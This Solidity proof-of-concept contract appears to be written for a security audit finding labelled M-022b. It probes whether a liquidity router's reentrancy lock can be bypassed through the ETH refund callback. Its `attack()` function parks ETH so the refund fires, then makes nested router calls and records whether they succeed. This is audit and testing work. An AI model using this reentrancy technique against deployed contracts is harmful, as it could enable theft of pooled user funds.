// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface IRouterLike {
    function provideLiquidityEth(address beneficiary, uint256 assetAmount) external payable;

    function redeemFromAmmPoolStEth(address beneficiary, uint256 ipTokenAmount) external;
}

/// @dev M-022b probe. The router's `_delegate` calls `_nonReentrantAfter()` unconditionally,
/// so a routed *view* selector releases the shared lock. The only attacker-controlled frame
/// that runs while the lock is held is the ETH refund callback in `_returnBackRemainingEth`.
/// The outer tx is always `provideLiquidityEth(this, 0.1 ether)` with a 1 ETH donation parked
/// in the router, which makes the router refund its whole balance to this contract and call
/// `receive()` with the lock still ENTERED.
contract ReentrancyProbe {
    address public immutable router;
    address public immutable steth;

    uint256 public mode;
    uint256 public callbacks;
    bool public preOk;
    bytes4 public preSel;
    bool public nestedOk;
    bytes4 public nestedSel;
    bytes public nestedRet;

    constructor(address _router, address _steth) {
        router = _router;
        steth = _steth;
    }

    receive() external payable {
        if (msg.sender != router) return;
        callbacks += 1;

        if (mode == 1 || mode == 3) {
            (bool ok, bytes memory d) = router.call(
                abi.encodeWithSignature("getIpTokenExchangeRate(address)", steth)
            );
            (preOk, preSel) = (ok, _sel(d));
        } else if (mode == 4) {
            (bool ok, bytes memory d) = router.call(abi.encodeWithSignature("unroutedProbeSelector()"));
            (preOk, preSel) = (ok, _sel(d));
        } else if (mode == 2) {
            (bool ok, bytes memory d) = router.call(abi.encodeWithSignature("paused(bytes4)", bytes4(0xdeadbeef)));
            (preOk, preSel) = (ok, _sel(d));
        }

        if (mode == 3) {
            (bool ok, bytes memory d) = router.call{value: 0.1 ether}(
                abi.encodeCall(IRouterLike.provideLiquidityEth, (address(this), uint256(0.1 ether)))
            );
            (nestedOk, nestedSel, nestedRet) = (ok, _sel(d), d);
        } else {
            (bool ok, bytes memory d) = router.call(
                abi.encodeCall(IRouterLike.redeemFromAmmPoolStEth, (address(this), uint256(1)))
            );
            (nestedOk, nestedSel, nestedRet) = (ok, _sel(d), d);
        }
    }

    /// @dev Parks `parkAmount` in the router first, so that the outer provide (which submits
    /// `assetAmount` to Lido) still leaves ETH on the router and `_returnBackRemainingEth`
    /// fires the callback. Self-contained per case: no cross-case state is relied on.
    function attack(uint256 m, uint256 assetAmount, uint256 parkAmount) external payable {
        mode = m;
        (bool ok, ) = router.call{value: parkAmount}("");
        require(ok, "park failed");
        IRouterLike(router).provideLiquidityEth{value: msg.value}(address(this), assetAmount);
    }

    function _sel(bytes memory d) private pure returns (bytes4 s) {
        if (d.length >= 4) {
            assembly {
                s := mload(add(d, 32))
            }
        }
    }
}
